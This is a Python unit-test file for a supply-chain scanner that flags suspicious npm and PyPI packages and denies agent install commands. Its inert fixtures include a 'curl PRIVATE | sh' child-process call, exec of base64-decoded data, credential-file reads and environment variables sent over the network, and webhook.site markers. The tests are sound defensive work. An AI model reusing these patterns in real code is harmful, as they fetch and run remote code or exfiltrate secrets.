"""Inert, synthetic detection fixtures. The scanner must never execute these inputs."""

import base64
import gzip
import hashlib
import io
import json
from pathlib import Path
import subprocess
import sys
import tarfile
import tempfile
import unittest

from test_workspace import ADG, ROOT, evidence

sys.path.insert(0, str(ROOT / "examples"))
from fixtures import make


def integrity(raw):
    return "sha512-" + base64.b64encode(hashlib.sha512(raw).digest()).decode()


def registry():
    return dict(
        resolved="https://registry.npmjs.org/demo/-/demo-1.0.0.tgz",
        version="1.0.0",
        integrity=integrity(b"fixture"),
    )


def lock(entry):
    return json.dumps(dict(lockfileVersion=3, packages={"node_modules/demo": entry}))


class Detection(unittest.TestCase):
    def setUp(self):
        home = tempfile.TemporaryDirectory()
        self.addCleanup(home.cleanup)
        self.root = Path(home.name)
        self.cache = self.root / "cache"
        self.cache.mkdir(mode=0o700)

    def cli(self, code, *args, raw=""):
        p = subprocess.run(
            [ADG, *args],
            text=True,
            capture_output=True,
            cwd=self.root,
            input=raw,
            env={"HOME": str(self.root), "PATH": ""},
            timeout=10,
        )
        self.assertEqual(p.returncode, code, (p.stdout, p.stderr))
        self.assertNotIn("PRIVATE", p.stdout + p.stderr)
        self.assertFalse((self.root / "unexpected").exists())
        return json.loads(p.stdout)

    def scan(self, name, value, code, *args):
        path = self.root / name
        path.write_bytes(value.encode() if isinstance(value, str) else value)
        data = self.cli(code, "--json", "inspect", path, *args)
        self.assertFalse(data["network"] or data["install_authorized"])
        row = data["reports"][0]
        self.assertEqual(
            row["input_sha256"], hashlib.sha256(path.read_bytes()).hexdigest()
        )
        return {f["rule"] for f in row["findings"]}

    def test_syntax_and_locations(self):
        for path, text, rule in [
            (
                "demo.py",
                "import requests as r\nr.post(\n 'PRIVATE')\nopen('.npmrc')",
                "source.credential-and-network",
            ),
            (
                "demo.py",
                "from base64 import b64decode as read\nexec(\n read(value))",
                "source.decode-and-execute",
            ),
            (
                "demo.ts",
                "import {spawn as start} from 'node:child_process';\nfetch('PRIVATE'); start(x);",
                "source.network-and-process",
            ),
            (
                "demo.cjs",
                "const cp=require('node:child_process'); cp.execSync('curl PRIVATE | sh')",
                "source.network-and-shell",
            ),
            ("demo.mjs", "new Function(atob(x))", "source.decode-and-execute"),
            (
                "demo.tsx",
                "const x = <p/>; process.dlopen(mod, path);",
                "source.native-loader",
            ),
            (
                "demo.js",
                "const x = process.env.API_KEY; fetch(url);",
                "source.credential-and-network",
            ),
            ("setup.py", "import subprocess as p\np.run([])", "python.startup-process"),
            ("setup.py", "keyring.get_password(x,y)", "python.startup-credential"),
            ("usercustomize.py", "eval(x)", "python.startup-dynamic"),
            (
                "sitecustomize.py",
                "from requests import get as read\nread(x)",
                "python.startup-network",
            ),
            ("demo.pth", "import demo", "python.startup"),
        ]:
            with self.subTest(path=path, text=text):
                self.assertIn(rule, self.scan(path, text, 10))
        for path, text in [
            ("demo.py", "# subprocess.run([])\nrequests.get(url)"),
            ("demo.py", "'''fetch(x) and .npmrc'''\nsubprocess.run([])"),
            ("demo.py", "example='eval(b64decode(x))'"),
            ("demo.js", "/* execSync(x) */fetch(x); // process.dlopen(mod, path);"),
            ("demo.pth", "lib\n# import demo"),
            ("demo.py", "import demo"),
        ]:
            self.assertFalse(self.scan(path, text, 0))

    def test_gaps_and_bad_json(self):
        for raw in [
            b"\x00",
            b"\xff",
            b"a" * 524289,
            b"b" * 32769,
            b"\n" * 30001,
            b"def PRIVATE(",
        ]:
            self.scan("demo.py", raw, 12)
        for text in [
            r'{"scripts":{},"\u0073cripts":{}}',
            r'{"scripts":{"install":"PRIVATE","install":""}}',
            '{"scripts":2}',
            '{"dependencies":{"x":5}}',
            "{}{}",
            '{"x":' + "[" * 70 + "0" + "]" * 70 + "}",
        ]:
            self.assertIn(
                "npm.invalid-or-unsupported", self.scan("package.json", text, 12)
            )
        self.scan("package-lock.json", '{"lockfileVersion":1}', 12)

    def test_manifest_and_integrity(self):
        for hook in [
            "prepare",
            "install",
            "preinstall",
            "postinstall",
            "prepublish",
            "preprepare",
            "postprepare",
        ]:
            raw = json.dumps({"scripts": {hook: "echo PRIVATE > unexpected"}})
            self.assertIn("npm.lifecycle", self.scan("package.json", raw, 10))
        self.assertFalse(
            self.scan("package.json", '{"scripts":{"test":"echo PRIVATE"}}', 0)
        )
        self.assertIn(
            "npm.nonstandard-source",
            self.scan("package.json", '{"dependencies":{"x":"file:PRIVATE"}}', 10),
        )
        self.assertIn("npm.native-build", self.scan("binding.gyp", "{}", 10))
        evidence(self.cache, "advisories:npm:demo==1.0.0", {})
        flags = ("--cache", self.cache)
        self.assertFalse(self.scan("package-lock.json", lock(registry()), 0, *flags))
        for change, rule, code in [
            ({"integrity": "sha512-abcd"}, "npm.integrity-missing-or-weak", 10),
            ({"hasInstallScript": True}, "npm.install-flag", 10),
            (
                {"resolved": "https://registry.npmjs.org.invalid/PRIVATE"},
                "npm.source-review",
                12,
            ),
            (
                {"resolved": "https://PRIVATE@registry.npmjs.org/x"},
                "npm.source-review",
                12,
            ),
            ({"link": True}, "npm.source-review", 12),
            ({"name": "other"}, "npm.alias", 12),
            ({"hasInstallScript": "false"}, "npm.invalid-or-unsupported", 12),
        ]:
            self.assertIn(
                rule,
                self.scan(
                    "npm-shrinkwrap.json", lock(registry() | change), code, *flags
                ),
            )
        evidence(
            self.cache,
            "advisories:npm:demo==1.0.0",
            {"vulns": [{"id": "MAL-TEST", "modified": "2026-01-01"}]},
        )
        self.assertIn(
            "advisory.malware",
            self.scan(
                "package-lock.json", lock(registry() | {"integrity": None}), 11, *flags
            ),
        )

    def test_mixed_inventory_keeps_hard_findings(self):
        doc = json.loads(lock(registry()))
        doc["packages"]["node_modules/local"] = {"link": True, "resolved": "PRIVATE"}
        evidence(
            self.cache,
            "advisories:npm:demo==1.0.0",
            {"vulns": [{"id": "MAL-TEST", "modified": "2026-01-01"}]},
        )
        rules = self.scan(
            "package-lock.json", json.dumps(doc), 11, "--cache", self.cache
        )
        self.assertTrue(
            {"npm.source-review", "advisory.malware", "npm.inventory-incomplete"}
            <= rules
        )
        raw = json.dumps(
            {"dependencies": {f"d{i}": "file:PRIVATE" for i in range(150)}}
        )
        self.assertIn("source.finding-limit", self.scan("package.json", raw, 12))

    def test_registry_binding_and_nested_names(self):
        evidence(self.cache, "advisories:npm:demo==1.0.0", {})
        for suffix in [
            "other/-/other-1.0.0.tgz",
            "demo/-/demo-2.0.0.tgz",
            "%2e%2e/demo",
            "demo/-/other-1.0.0.tgz",
        ]:
            entry = registry() | {"resolved": "https://registry.npmjs.org/" + suffix}
            rules = self.scan(
                "package-lock.json", lock(entry), 12, "--cache", self.cache
            )
            self.assertIn("npm.artifact-identity", rules)
        bad = lock(registry()).replace(
            "node_modules/demo", "workspace/notnode_modules/demo"
        )
        self.assertIn(
            "npm.inventory-incomplete",
            self.scan("package-lock.json", bad, 12, "--cache", self.cache),
        )
        evidence(
            self.cache,
            "advisories:npm:demo==1.0.0",
            {"vulns": [{"id": "MAL-TEST", "modified": "2026-01-01"}]},
        )
        self.assertIn(
            "advisory.malware",
            self.scan("package-lock.json", lock(entry), 11, "--cache", self.cache),
        )

    def test_loading_paths_and_source_encodings(self):
        self.assertIn(
            "python.startup", self.scan("extra.pth", b"\xef\xbb\xbfimport demo\n", 10)
        )
        self.assertIn(
            "python.startup", self.scan("demo.pth", b"# comment\rimport demo\r", 10)
        )
        self.assertIn(
            "source.encoding", self.scan("demo.py", "# coding: latin-1\npass\n", 12)
        )
        self.assertIn(
            "source.network-and-process",
            self.scan(
                "index.js",
                "const {spawn: launch} = require('node:child_process'); fetch(url); launch(x);",
                10,
            ),
        )
        self.assertIn(
            "source.credential-and-network",
            self.scan(
                "index.ts",
                "import fetch from 'node-fetch'; fetch(url); const x = process.env.API_KEY;",
                10,
            ),
        )
        self.assertIn(
            "source.network-and-process",
            self.scan(
                "demo.py", "import httpx as http\nhttp.get(url)\nsubprocess.run([])", 10
            ),
        )

    def test_case_ambiguous_wheel_and_cross_wheel_layout(self):
        policy = ROOT / "examples/demo.toml"
        wheel = make(self.root, "demo", ["DEMO-1.0.DATA/purelib/demo_sdk/entry.py"])
        self.cli(12, "--json", "--policy", policy, "inspect", wheel)
        first = make(self.root, "first", ["shared"])
        second = make(self.root, "second", ["shared/part.py"])
        self.assertIn(
            "file.directory-collision",
            str(self.cli(11, "--json", "--policy", policy, "inspect", first, second)),
        )

    def test_incomplete_advisory_data_never_clears_a_pin(self):
        for rec in [
            {"id": "MAL-TEST", "modified": "2026-01-01", "withdrawn": "invalid"},
            {"id": "MAL-TEST", "modified": "2026-01-01", "withdrawn": "2026-02-29T00:00:00Z"},
            {"id": "MAL-TEST", "modified": "2026-01-01", "withdrawn": "2026-01-02T00:00:00"},
            {"id": "MAL-TEST", "modified": "2026-01-01", "withdrawn": "2026-01-02T00:00:00Z?"},
            {"id": "MAL-TEST", "modified": "2026-01-01", "withdrawn": "1969-12-31T23:59:59Z"},
            {
                "id": "MAL-TEST",
                "modified": "2026-01-01",
                "withdrawn": "2099-01-01T00:00:00Z",
            },
        ]:
            evidence(self.cache, "advisories:npm:demo==1.0.0", {"vulns": [rec]})
            self.cli(
                12,
                "request",
                "demo",
                "1.0.0",
                "--ecosystem",
                "npm",
                "--cache",
                self.cache,
                "--json",
            )

    def test_advisory_siblings_and_private_evidence(self):
        key = "advisories:npm:demo==1.0.0"
        args = (
            "request",
            "demo",
            "1.0.0",
            "--ecosystem",
            "npm",
            "--cache",
            self.cache,
            "--json",
        )
        evidence(
            self.cache,
            key,
            {"vulns": [{}, {"id": "MAL-TEST", "modified": "2026-01-01"}]},
        )
        report = self.cli(11, *args)
        self.assertIn("advisory.malware", str(report))
        self.assertIn("advisory.invalid-record", str(report))
        evidence(
            self.cache,
            key,
            {
                "vulns": [
                    {
                        "id": "MAL-TEST",
                        "modified": "2026-01-01",
                        "withdrawn": "2026-01-02T00:00:00Z",
                    }
                ]
            },
        )
        self.cli(0, *args)
        cache_record = self.cache / hashlib.sha256(key.encode()).hexdigest()
        cache_record.chmod(0o666)
        self.cli(12, *args)
        cache_record.chmod(0o600)
        (self.root / "linked-record").hardlink_to(cache_record)
        self.cli(12, *args)

    def test_late_block_survives_finding_cap(self):
        vulns = [{"id": f"TEST-{i}", "modified": "2026-01-01"} for i in range(500)]
        vulns.append({"id": "MAL-TEST", "modified": "2026-01-01"})
        evidence(self.cache, "advisories:npm:demo==1.0.0", {"vulns": vulns})
        result = self.cli(
            11,
            "request",
            "demo",
            "1.0.0",
            "--ecosystem",
            "npm",
            "--cache",
            self.cache,
            "--json",
        )
        self.assertEqual(len(result["findings"]), 500)
        self.assertIn("advisory.malware", str(result["findings"]))

    def test_wheel_request_and_hook_share_bytes(self):
        w = make(
            self.root,
            "demo",
            [],
            contents={
                "demo/start.py": b"import requests as r\nr.get('PRIVATE')\nsubprocess.run([])\n"
            },
        )
        sha = hashlib.sha256(w.read_bytes()).hexdigest()
        (self.cache / ("wheel-" + sha)).write_bytes(w.read_bytes())
        item = dict(
            filename=w.name,
            url="https://files.pythonhosted.org/packages/" + w.name,
            hashes={"sha256": sha},
            yanked=False,
        )
        evidence(self.cache, "pypi:demo", {"name": "demo", "files": [item]})
        evidence(self.cache, "advisories:demo==1.0", {})
        for args in [("request", "demo", "1.0"), ("inspect", w)]:
            report = self.cli(10, "--json", "--cache", self.cache, *args)
            self.assertIn(sha, str(report))
            self.assertIn("demo/start.py:2", report["findings"][0]["subject"])
            self.assertIn("line 3", report["findings"][0]["evidence"])
        event = {
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": {"command": "pip install demo==1.0"},
        }
        hook = self.cli(
            0, "hook", "codex", "--cache", self.cache, raw=json.dumps(event)
        )
        self.assertIn("source.network-and-process", str(hook))
        self.assertIn("deny", str(hook))
        bad = make(
            self.root, "bad", [], contents={"code.py": b"eval(atob(x))"}, corrupt=True
        )
        self.assertNotIn(
            "decode-and-execute", str(self.cli(12, "--json", "inspect", bad))
        )
        layout = make(self.root, "conflict", ["demo", "demo/child.py"])
        self.cli(12, "--json", "inspect", layout)

    def archive(self, items, executable=False):
        raw = io.BytesIO()
        with tarfile.open(fileobj=raw, mode="w:gz") as archive:
            for path, body in items:
                entry = tarfile.TarInfo(path)
                if executable:
                    entry.mode = 0o755
                if body is None:
                    entry.type = tarfile.SYMTYPE
                    entry.linkname = "PRIVATE"
                    archive.addfile(entry)
                else:
                    entry.size = len(body)
                    archive.addfile(entry, io.BytesIO(body))
        return raw.getvalue()

    def member_scan(self, name, body, code, executable=False):
        raw = self.archive(
            [("package/package.json", b"{}"), ("package/" + name, body)],
            executable=executable,
        )
        return self.scan("demo.tgz", raw, code, "--integrity", integrity(raw))

    def member_report(self, name, data, code=12, executable=False):
        archive = self.archive(
            [("package/package.json", b"{}"), ("package/" + name, data)],
            executable=executable,
        )
        path = self.root / "member.tgz"
        path.write_bytes(archive)
        result = self.cli(
            code,
            "--offline",
            "--json",
            "inspect",
            path,
            "--integrity",
            integrity(archive),
        )
        self.assertFalse(result["install_authorized"] or result["network"])
        return result["reports"][0]["findings"]

    def test_large_source_keeps_one_scope_and_original_locations(self):
        pad = (b"// " + b"x" * 1020 + b"\n") * 513
        for name in ("large.js", "large.mjs", "large.cjs", "large.ts", "large.mts", "large.cts"):
            with self.subTest(name=name):
                body = (
                    b"import { spawn as start } from 'node:child_process';\n"
                    b"fetch(example);\n" + pad + b"start(value);\nprocess.dlopen(example);"
                )
                findings = self.member_report(name, body, 10)
                by_rule = {f["rule"]: f for f in findings}
                self.assertEqual(
                    set(by_rule),
                    {"npm.large-source", "source.network-and-process", "source.native-loader"},
                )
                self.assertEqual(by_rule["source.native-loader"]["subject"], "package/" + name + ":517")
        start = b"const x=process.env; const data=JSON.stringify({v:x});\n"
        end = b"const r=https.request(opts); r.end(data);"
        self.assertIn(
            "source.environment-transfer",
            self.member_scan("example.js", start + pad + end, 10),
        )
        self.assertEqual(
            self.member_scan("example.js", start + pad + end.replace(b"(data)", b"(other)"), 10),
            {"npm.large-source"},
        )

    def test_large_source_boundaries_and_decoys(self):
        block = b"// " + b"x" * 1020 + b"\n"
        limit = block * 512
        self.assertEqual(self.member_scan("ok.js", limit, 0), set())
        for body in (limit + b"\n", limit * 4):
            self.assertEqual(self.member_scan("ok.js", body, 10), {"npm.large-source"})
        self.assertEqual(
            self.member_scan("big.js", limit * 4 + b"\n", 12), {"source.incomplete"}
        )
        # Place a multibyte character across an input read, then a call
        # across the 512 KiB boundary. A chunk-local search would miss it.
        utf8 = b"// " + b"x" * 1020 + "€\n".encode()
        body = block * 31 + utf8 + block * 479 + b" " * 1014 + b"process.dlopen(example);"
        self.assertIn("source.native-loader", self.member_scan("large.js", body, 10))
        for tail in (b"// process.dlopen(example)", b"const s='process.dlopen(example)';"):
            self.assertEqual(
                self.member_scan("large.js", limit + tail, 10), {"npm.large-source"}
            )
        # The oversized path is restricted to integrity-bound JS and TS.
        self.scan("standalone.js", limit + b"fetch(example);", 12)
        self.member_scan("other.py", limit + b"\n", 12)
        raw = self.archive([("package/package.json", b"{}"), ("package/main.js", body)])
        self.assertEqual(
            self.scan("bad.tgz", raw, 11, "--integrity", integrity(b"other")),
            {"npm.integrity-mismatch"},
        )
        self.assertEqual(
            self.scan("untrusted.tgz", raw, 12), {"npm.no-trusted-tarball-binding"}
        )

    def test_large_source_preserves_original_yara_and_all_gaps(self):
        pad = (b"// " + b"z" * 1020 + b"\n") * 512
        # Match on the original bytes across a boundary, even when source
        # inspection stops for another reason. Never emit the private text.
        head = b"// .npmrc .pypirc PRIVATE\n"
        tail = b"// webhook.site/example\n"
        for bad in [
            b"function broken(",
            b"\x00",
            b"\xff",
            b"\n" * 30001,
            b"const s='" + b"," * 33000 + b"';",
            b"const a=" + b"(" * 140 + b"x" + b")" * 140,
            b"x();" * 26000,
        ]:
            rules = self.member_scan("large.js", head + pad + bad + b"\n" + tail, 12)
            self.assertIn("yara.credential-bundle", rules)
            self.assertNotIn("npm.large-source", rules)
        # Both halves alone are below the node cap. The dense region spans
        # the aligned boundary, so it must still be rejected.
        self.member_scan("large.js", pad[:-52000] + b"x();" * 26000, 12)
        self.member_scan("large.js", pad + b"const x=" + b"1;" * 120000, 12)

    def test_large_documentation_preserves_scope_and_original_lines(self):
        docs = b"/**\r\n" + b" * documented entry\r\n" * 30000 + b" */\r\n"
        data = (
            b"import { spawn as start } from 'node:child_process';\r\nfetch(example);\r\n"
            + docs + b"start(value);\r\nprocess.dlopen(example);"
        )
        hits = {f["rule"]: f for f in self.member_report("doc.mjs", data, 10)}
        self.assertEqual(set(hits), {"npm.large-source", "source.network-and-process", "source.native-loader"})
        self.assertIn("documentation", hits["npm.large-source"]["evidence"])
        self.assertEqual(hits["source.native-loader"]["subject"], "package/doc.mjs:30006")
        self.assertEqual(
            self.member_scan("doc.d.ts", docs + b"declare const name: string;", 10),
            {"npm.large-source"},
        )
        self.assertEqual(self.scan("standalone.js", data, 12), {"source.incomplete"})
        self.assertEqual(
            self.member_scan("small.js", b"/**\n" + b" * x\n" * 30000 + b" */\n", 12),
            {"source.line-limit"},
        )

    def test_line_count_keeps_gap_and_recovers_original_byte_offsets(self):
        head = b"\xef\xbb\xbf// .npmrc .pypirc PRIVATE\r\n"
        body = head + b"// regular comment\r\n" * 30000 + (
            b"// webhook.site/example\r\n"
            b"const note = 'new Worker(example)'; /* eval(value) */\r\n"
            b"require('node:child_process'); process.dlopen(value);\r\n"
            b"WebAssembly.instantiate(bytes);"
        )
        findings = self.member_report("lines.cjs", body)
        hits = {f["rule"]: f for f in findings}
        self.assertEqual(set(hits), {
            "source.line-limit", "yara.credential-bundle", "npm.partial-process",
            "npm.partial-native", "npm.partial-wasm",
        })
        self.assertEqual(hits["source.line-limit"]["evidence"], "Source line count limit.")
        for group, spelling in [
            ("process", b"require"), ("native", b"process.dlopen"), ("wasm", b"WebAssembly")
        ]:
            hit = hits["npm.partial-" + group]
            self.assertEqual(hit["decision"], "REVIEW")
            self.assertEqual(hit["subject"], f"package/lines.cjs [byte {body.index(spelling)}]")

    def test_line_count_documentation_cannot_hide_other_limits(self):
        docs = b"/**\n" + b" * documented entry\n" * 30000 + b" */\n"
        for tail in [
            b"function unclosed(",
            b"\x00",
            b"\xff",
            b"(" * 140 + b"x" + b")" * 140,
            b"x();" * 26000,
            b"x();" * 145000,
            b"\n" * 30000,
            b"'" + b"x" * 33000 + b"';",
        ]:
            with self.subTest(length=len(tail)):
                self.assertNotIn("npm.large-source", self.member_scan("large.js", docs + tail, 12))
        # A JSDoc lookalike in a template only passes the cheap initial filter.
        fake = b"const value = \x60\n" + docs + b"\x60;\nnew Worker(url);"
        self.assertEqual(
            self.member_scan("fake.js", fake, 12), {"source.line-limit", "npm.partial-worker"}
        )

    def test_density_stop_preserves_primary_calls_and_reports_late_locations(self):
        head = (
            b"\xef\xbb\xbf// .npmrc .pypirc PRIVATE\r\n"
            b"process.dlopen(first); WebAssembly.instantiate(bytes);\r\n"
            b"new Function(atob(value));"
        )
        dense = b"x();" * 26000
        pad = (b"// " + b"x" * 1020 + b"\r\n") * 430
        body = head + dense + b"\r\n" + pad + (
            b"process.dlopen(last); require('node:child_process'); new Worker(url);"
            b"\n// webhook.site/example"
        )
        findings = self.member_report("dense.mjs", body)
        hits = {f["rule"]: f for f in findings}
        self.assertEqual(len(hits), len(findings))
        self.assertEqual(set(hits), {
            "source.syntax-or-limit", "source.native-loader", "source.wasm-instantiation",
            "source.decode-and-execute", "yara.credential-bundle",
            "npm.partial-native", "npm.partial-process", "npm.partial-worker",
        })
        self.assertEqual(hits["source.syntax-or-limit"]["evidence"], "Syntax tree node limit in a 512 KiB region.")
        self.assertEqual(hits["source.native-loader"]["subject"], "package/dense.mjs:2")
        for kind, token in [("native", b"process.dlopen"), ("process", b"require"), ("worker", b"Worker")]:
            hit = hits["npm.partial-" + kind]
            self.assertEqual(hit["decision"], "REVIEW")
            self.assertEqual(hit["subject"], f"package/dense.mjs [byte {body.rindex(token)}]")

    def test_density_stop_excludes_literals_and_complete_scans_keep_ast_only(self):
        pad = (b"// " + b"z" * 1020 + b"\n") * 515
        decoys = (
            b"const s = 'process.dlopen(x)'; /* require('child_process'); */"
            b"const r = /new Worker(x)/; class Example { eval(x) {} }"
        )
        body = b"x();" * 26000 + b"\n" + pad + decoys
        self.assertEqual(self.member_scan("dense.cjs", body, 12), {"source.syntax-or-limit"})
        self.assertEqual(
            self.member_scan("ok.js", pad + decoys + b"process.dlopen(value);", 10),
            {"npm.large-source", "source.native-loader"},
        )
        self.assertEqual(self.scan("plain.js", body, 12), {"source.incomplete"})

    def test_density_stop_denies_hook_even_with_fresh_advisory_evidence(self):
        pad = (b"// " + b"x" * 1020 + b"\n") * 430
        self.check_incomplete_hook(b"x();" * 26000 + b"\n" + pad + b"new Worker(url);")

    def test_work_stop_collects_partial_evidence_without_completing_source(self):
        # The tail is beyond the parser work stop. Offsets must refer to
        # the original bytes, including BOM and CRLF, even in minified JS.
        body = (
            b"\xef\xbb\xbf// .npmrc .pypirc PRIVATE\r\n" + b"x();" * 145000
            + b"\r\nrequire('node:child_process'); new Worker(url);"
            + b"WebAssembly.instantiate(bytes); new Function(value);"
            + b"process.dlopen(example);process.dlopen(second);\n// webhook.site/example"
        )
        findings = self.member_report("bundle.mjs", body)
        by_rule = {f["rule"]: f for f in findings}
        self.assertEqual(len(by_rule), len(findings))
        self.assertIn("yara.credential-bundle", by_rule)
        self.assertNotIn("npm.large-source", by_rule)
        gap = by_rule["source.syntax-or-limit"]
        self.assertEqual(gap["decision"], "UNKNOWN")
        self.assertEqual(gap["evidence"], "Large source parser work limit.")
        for category, spelling in [
            ("process", b"require"), ("worker", b"Worker"), ("wasm", b"WebAssembly"),
            ("dynamic", b"Function"), ("native", b"process.dlopen"),
        ]:
            hit = by_rule["npm.partial-" + category]
            self.assertEqual(hit["decision"], "REVIEW")
            self.assertEqual(hit["subject"], f"package/bundle.mjs [byte {body.index(spelling)}]")
            self.assertIn("partial lexical", hit["evidence"])

    def test_work_stop_does_not_promote_text_or_methods_to_calls(self):
        data = b"x();" * 145000 + (
            b"class C { run() {} eval(x) {return x} }\n"
            b"const note = 'new Worker(value)'; // process.dlopen(value)\n"
            b"/* require('child_process') */ const r = /WebAssembly.instantiate(x)/;"
        )
        findings = self.member_report("bundle.js", data)
        self.assertEqual([f["evidence"] for f in findings], ["Large source parser work limit."])

    def test_work_stop_denies_hook_even_with_fresh_advisory_evidence(self):
        self.check_incomplete_hook(b"x();" * 145000 + b"new Worker(url);")

    def test_line_count_denies_hook_even_with_fresh_advisory_evidence(self):
        fake = b"const s = \x60\n" + b"/** documented entry */\n" * 30001 + b"\x60;\nnew Worker(url);"
        self.check_incomplete_hook(fake)

    def check_incomplete_hook(self, data):
        raw = self.archive([
            ("package/package.json", b'{"name":"demo","version":"1.0.0"}'),
            ("package/bundle.cjs", data),
        ])
        path = self.root / "demo.tgz"
        path.write_bytes(raw)
        common = ("--offline", "--json", "--cache", self.cache)
        self.cli(12, *common, "cache-npm", "demo", "1.0.0", path, "--integrity", integrity(raw))
        evidence(self.cache, "advisories:npm:demo==1.0.0", {})
        out = self.cli(12, *common, "request", "demo", "1.0.0", "--ecosystem", "npm")
        self.assertEqual(out["assessment"]["advisories"], "FRESH")
        self.assertEqual(out["assessment"]["local"], "UNKNOWN")
        self.assertTrue(out["assessment"]["local_incomplete"] and out["assessment"]["local_review"])
        self.assertFalse(out["install_authorized"] or out.get("network", False))
        event = {
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": {"command": "npm install demo@1.0.0"},
        }
        response = self.cli(0, "--offline", "hook", "codex", "--cache", self.cache, raw=json.dumps(event))
        self.assertEqual(response["hookSpecificOutput"]["permissionDecision"], "deny")

    def test_large_source_request_and_hook_keep_review_without_authorization(self):
        pad = (b"// " + b"x" * 1020 + b"\n") * 512
        raw = self.archive(
            [
                ("package/package.json", b'{"name":"demo","version":"1.0.0"}'),
                ("package/main.js", pad + b"process.dlopen(example);"),
            ]
        )
        path = self.root / "demo.tgz"
        path.write_bytes(raw)
        common = ("--offline", "--json", "--cache", self.cache)
        self.cli(
            12, *common, "cache-npm", "demo", "1.0.0", path, "--integrity", integrity(raw)
        )
        event = {
            "hook_event_name": "PreToolUse",
            "tool_name": "Bash",
            "tool_input": {"command": "npm install demo@1.0.0"},
        }
        for code in (12, 10):
            if code == 10:
                evidence(self.cache, "advisories:npm:demo==1.0.0", {})
            out = self.cli(code, *common, "request", "demo", "1.0.0", "--ecosystem", "npm")
            self.assertFalse(out["install_authorized"] or out.get("network", False))
            self.assertEqual(out["artifact_sha256"], hashlib.sha256(raw).hexdigest())
            self.assertEqual(out["assessment"]["local"], "REVIEW")
            result = self.cli(
                0, "--offline", "hook", "codex", "--cache", self.cache, raw=json.dumps(event)
            )
            hook = result["hookSpecificOutput"]
            self.assertEqual(hook["permissionDecision"], "deny")
            self.assertIn("source.native-loader", hook["permissionDecisionReason"])

    def test_large_source_embedded_wasm_never_approves_binary(self):
        pad = (b"// " + b"z" * 1020 + b"\n") * 512
        wasm = b"\0asm\x01\0\0\0"
        token = base64.b64encode(wasm)
        for prefix in (b"", b"data:application/wasm;base64,", b"data:application/octet-stream;base64,"):
            text = b'const payload="' + prefix + token + b'";'
            findings = self.member_report("bundle.js", pad + text)
            self.assertEqual(
                {f["rule"] for f in findings},
                {"npm.large-source", "npm.wasm-payload", "package.uninspected-members"},
            )
            hit = next(f for f in findings if f["rule"] == "npm.wasm-payload")
            self.assertIn(hashlib.sha256(wasm).hexdigest(), hit["evidence"])
            self.assertIn("base64 at byte", hit["subject"])
            self.assertNotIn(token.decode(), str(findings))
        body = b'const payload="' + base64.b64encode(wasm + bytes(550000)) + b'";'
        rules = self.member_scan("large.mjs", body, 12)
        self.assertTrue({"npm.wasm-payload", "package.uninspected-members", "source.incomplete"} <= rules)
        self.assertIn(
            "npm.embedded-wasm-limit",
            self.member_scan("many.js", pad + (b"'" + token + b"';") * 5, 12),
        )
        self.assertIn(
            "npm.embedded-wasm-incomplete",
            self.member_scan("bad.js", pad + b"'" + token + b"!';", 12),
        )
        self.assertEqual(
            self.member_scan("ordinary.js", pad + b"const x='QUJDREVGRw==';", 10),
            {"npm.large-source"},
        )

    def test_wasm_host_calls_are_distinct_from_strings_and_compilation(self):
        for statement in (
            b"WebAssembly.instantiate(mod, host)",
            b"globalThis.WebAssembly?.instantiateStreaming(response, host)",
            b"new window.WebAssembly.Instance(mod, host)",
            b"self.WebAssembly['instantiate'](mod, host)",
        ):
            result = self.member_report("index.js", b"// PRIVATE\n" + statement, 10)
            self.assertEqual([f["rule"] for f in result], ["source.wasm-instantiation"])
            self.assertTrue(result[0]["subject"].endswith(":2"))
        for statement in (
            b"const doc='WebAssembly.instantiate(mod)'",
            b"// new WebAssembly.Instance(mod)",
            b"WebAssembly.validate(bytes); WebAssembly.compile(bytes)",
            b"new WebAssembly.Module(bytes)",
            b"const f=WebAssembly.instantiate; x.WebAssembly.instantiate(bytes)",
            b"custom.instantiate(mod); WebAssembly.instantiateOther(bytes)",
        ):
            self.assertEqual(self.member_scan("index.js", statement, 0), set())

    def test_wasm_host_evidence_never_clears_a_source_gap(self):
        call = b"WebAssembly.instantiate(mod);"
        for js, rule in (
            (b"const a='PRIVATE\0';" + call, "source.incomplete"),
            (b"const a='" + b"A" * 40000 + b"';" + call, "source.line-limit"),
            (b"const a='" + b";" * 40000 + b"';" + call, "source.line-limit"),
        ):
            self.assertEqual(
                self.member_scan("x.js", js, 12), {rule, "source.wasm-instantiation"}
            )
        for js in (
            b"// PRIVATE\0\n" + call,
            b"let\0value=3;" + call,
            b"const a='\0';" + call + b"(",
            b"const a='WebAssembly.instantiate(bytes)\0';",
            b"\xff\0" + call,
            b" " * 524288 + call,
        ):
            self.assertEqual(self.member_scan("x.js", js, 12), {"source.incomplete"})

    def test_wasm_start_traversal_retains_unknown(self):
        def section(kind, body):
            return bytes([kind, len(body)]) + body

        mod = (
            b"\0asm\x01\0\0\0"
            + section(1, b"\x01\x60\0\0")
            + section(2, b"\x01\x07PRIVATE\x01f\0\0")
        )
        result = self.member_report("fake.png", mod + section(8, b"\0"))
        self.assertIn("0 defined and 1 imported", str(result))
        mod += section(3, b"\x02\0\0") + section(8, b"\x01")
        for code, expected in [
            (b"\x10\x02", "2 defined and 1 imported"),
            (b"\x10\x01", "1 defined and 0 imported"),
            (b"\x11\0\0", "Indirect call targets unresolved"),
            (b"\x10\x42", "Start function analysis incomplete"),
            (b"\xfd\x11", "Start function analysis incomplete"),
        ]:
            bodies = (
                b"\x02"
                + bytes([len(code) + 2])
                + b"\0"
                + code
                + b"\x0b\x04\0\x10\0\x0b"
            )
            result = self.member_report("code.wasm", mod + section(10, bodies))
            self.assertIn(expected, str(result))
            self.assertIn("Declares a start function", str(result))
            self.assertIn("package.uninspected-members", str(result))

    def test_mach_init_evidence_is_bound_to_the_member(self):
        import struct

        header = struct.pack("<8I", 0xFEEDFACF, 0x0100000C, 0, 6, 1, 152, 0, 0)
        segment = bytearray(152)
        struct.pack_into("<II", segment, 0, 25, len(segment))
        struct.pack_into("<QQ", segment, 40, 184, 16)
        struct.pack_into("<I", segment, 64, 1)
        struct.pack_into("<QI", segment, 112, 16, 184)
        segment[136] = 9
        for offset, expected in [
            (184, "initializer slots: 2"),
            (185, "initialization inventory incomplete"),
        ]:
            struct.pack_into("<I", segment, 120, offset)
            body = header + segment + bytes(16)
            findings = self.member_report("example.node", body)
            self.assertIn(expected, str(findings))
            self.assertIn(hashlib.sha256(body).hexdigest(), str(findings))
            self.assertIn("package.uninspected-members", str(findings))
            self.assertIn("Header targets arm64.", str(findings))

